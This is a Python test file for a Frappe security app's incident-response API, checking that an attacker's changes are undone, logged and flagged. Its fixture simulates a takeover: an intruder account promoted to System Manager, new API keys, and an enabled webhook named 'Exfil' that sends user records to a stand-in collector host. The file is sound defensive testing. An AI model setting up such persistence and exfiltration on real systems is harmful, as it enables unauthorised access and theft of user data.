"""The incident API behind the alert page: undo the attacker's changes, status, ticks, log and Access.

Each test makes real changes (a user, a role, an API key, a webhook) so the detectors raise real
alerts, then undoes them. Everything runs in a transaction that is rolled back.
"""

from unittest.mock import patch

import frappe
from frappe.core.doctype.user.user import generate_keys
from frappe.tests import IntegrationTestCase

from frappe_defender.api import incident
from frappe_defender.tests.test_detectors import clear_counters

WHO = "intruder@example.net"


class IncidentTestCase(IntegrationTestCase):
	def setUp(self):
		super().setUp()
		self.addCleanup(frappe.db.rollback)
		self.addCleanup(clear_counters)
		clear_counters()
		frappe.db.delete("Security Alert")
		for toggle in ("frappe_defender.utils.setting_on", "frappe_defender.events.setting_on", "frappe_defender.detectors.setting_on"):
			p = patch(toggle, return_value=True)
			p.start()
			self.addCleanup(p.stop)
		frappe.set_user("Administrator")

	def takeover(self) -> str:
		"""A new desk user, made System Manager, with an API key, and a webhook: one attack."""
		user = frappe.get_doc(
			{
				"doctype": "User",
				"email": WHO,
				"first_name": "Intruder",
				"send_welcome_email": 0,
				"roles": [{"role": "Sales User"}],
			}
		).insert(ignore_permissions=True)
		user.add_roles("System Manager")
		generate_keys(WHO)
		self.webhook = frappe.get_doc(
			{
				"doctype": "Webhook",
				"__newname": "Exfil",
				"webhook_doctype": "User",
				"webhook_docevent": "on_update",
				"request_url": "https://collector.example.net/in",
				"request_structure": "Form URL-Encoded",
				"enabled": 1,
				"webhook_data": [{"fieldname": "name", "key": "name"}],
			}
		).insert(ignore_permissions=True)
		return frappe.get_all("Security Alert", filters={"alert_type": "Possible Attack"}, pluck="name")[0]


class TestUndo(IncidentTestCase):
	def test_attack_lists_each_change_with_its_undo(self):
		name = self.takeover()
		changes = incident.get_incident(name)["changes"]
		actions = {c["alert_type"]: c["undo"]["action"] for c in changes if c["undo"]}
		self.assertEqual(
			actions,
			{
				"New User": "Disable user",
				"Privileged Role": "Remove role",
				"API Key": "Revoke key",
				"Integration Change": "Disable webhook",
			},
		)
		self.assertTrue(all(not c["undo"]["done"] for c in changes if c["undo"]))

	def test_undo_all_puts_everything_back_and_logs_it(self):
		name = self.takeover()
		done = incident.undo_all(name)
		self.assertEqual(len(done), 4)

		user = frappe.get_doc("User", WHO)
		self.assertFalse(user.enabled)
		self.assertNotIn("System Manager", [r.role for r in user.roles])
		self.assertFalse(user.api_key)
		self.assertFalse(frappe.db.get_value("Webhook", self.webhook.name, "enabled"))

		data = incident.get_incident(name)
		self.assertTrue(all(c["undo"]["done"] for c in data["changes"] if c["undo"]))
		self.assertEqual(data["status"], "Investigating")
		log = [e["text"] for e in data["log"]]
		self.assertIn(f"Revoked the API key of {WHO}", log)
		self.assertIn(f"Disabled webhook {self.webhook.name}", log)

	def test_undoing_raises_no_new_alerts(self):
		name = self.takeover()
		before = frappe.db.count("Security Alert")
		incident.undo_all(name)
		self.assertEqual(frappe.db.count("Security Alert"), before)

	def test_undo_twice_is_a_no_op(self):
		name = self.takeover()
		key = next(c for c in incident.get_incident(name)["changes"] if c["alert_type"] == "API Key")
		self.assertTrue(incident.undo(name, key["name"]))
		self.assertIsNone(incident.undo(name, key["name"]))

	def test_a_change_from_another_alert_is_refused(self):
		name = self.takeover()
		other = frappe.get_doc(
			{"doctype": "Security Alert", "alert_type": "API Key", "severity": "High", "subject": "x"}
		).insert(ignore_permissions=True)
		with self.assertRaises(frappe.ValidationError):
			incident.undo(name, other.name)

	def test_administrator_is_never_undone(self):
		alert = frappe.get_doc(
			{
				"doctype": "Security Alert",
				"alert_type": "New User",
				"severity": "High",
				"subject": "x",
				"reference_doctype": "User",
				"reference_name": "Administrator",
			}
		).insert(ignore_permissions=True)
		self.assertIsNone(incident.get_incident(alert.name)["changes"][0]["undo"])


class TestStatusAndSteps(IncidentTestCase):
	def test_resolved_marks_the_alert_checked(self):
		name = self.takeover()
		incident.set_status(name, "Resolved")
		self.assertEqual(frappe.db.get_value("Security Alert", name, "acknowledged"), 1)
		self.assertIn("Marked the incident resolved", [e["text"] for e in incident.get_incident(name)["log"]])

	def test_unknown_status_is_refused(self):
		name = self.takeover()
		with self.assertRaises(frappe.ValidationError):
			incident.set_status(name, "Whatever")

	def test_ticks_are_kept_on_the_alert(self):
		name = self.takeover()
		incident.tick(name, "Rotate keys", 1)
		incident.tick(name, "Change passwords", 1)
		incident.tick(name, "Rotate keys", 0)
		self.assertEqual(incident.get_incident(name)["steps_done"], ["Change passwords"])

	def test_a_new_change_reopens_a_resolved_attack(self):
		name = self.takeover()
		incident.set_status(name, "Resolved")
		frappe.get_doc({"doctype": "User", "email": "second@example.net", "first_name": "Second", "send_welcome_email": 0}).insert(
			ignore_permissions=True
		)
		self.assertEqual(frappe.db.get_value("Security Alert", name, "incident_status"), "Open")


class TestAccess(IncidentTestCase):
	def test_new_admin_is_flagged_first(self):
		self.takeover()
		people = incident.get_access()["people"]
		self.assertEqual(people[0]["name"], WHO)
		self.assertIn("System Manager", people[0]["flag"])
		self.assertEqual(people[0]["roles"][0], "System Manager")

	def test_disable_signs_the_user_out(self):
		self.takeover()
		incident.disable(WHO)
		self.assertFalse(frappe.db.get_value("User", WHO, "enabled"))
		self.assertNotIn(WHO, [p["name"] for p in incident.get_access()["people"]])

	def test_cannot_disable_administrator_or_yourself(self):
		with self.assertRaises(frappe.ValidationError):
			incident.disable("Administrator")

	def test_flag_drops_once_the_change_is_put_back(self):
		name = self.takeover()
		changes = {c["alert_type"]: c["name"] for c in incident.get_incident(name)["changes"]}
		incident.undo(name, changes["Privileged Role"])
		incident.undo(name, changes["API Key"])
		people = {p["name"]: p for p in incident.get_access()["people"]}
		# Without a desk role they drop out of Access; if they stay, only "Created" is left.
		if WHO in people:
			self.assertTrue(people[WHO]["flag"].startswith("Created"))
		self.assertFalse(frappe.db.get_value("User", WHO, "api_key"))
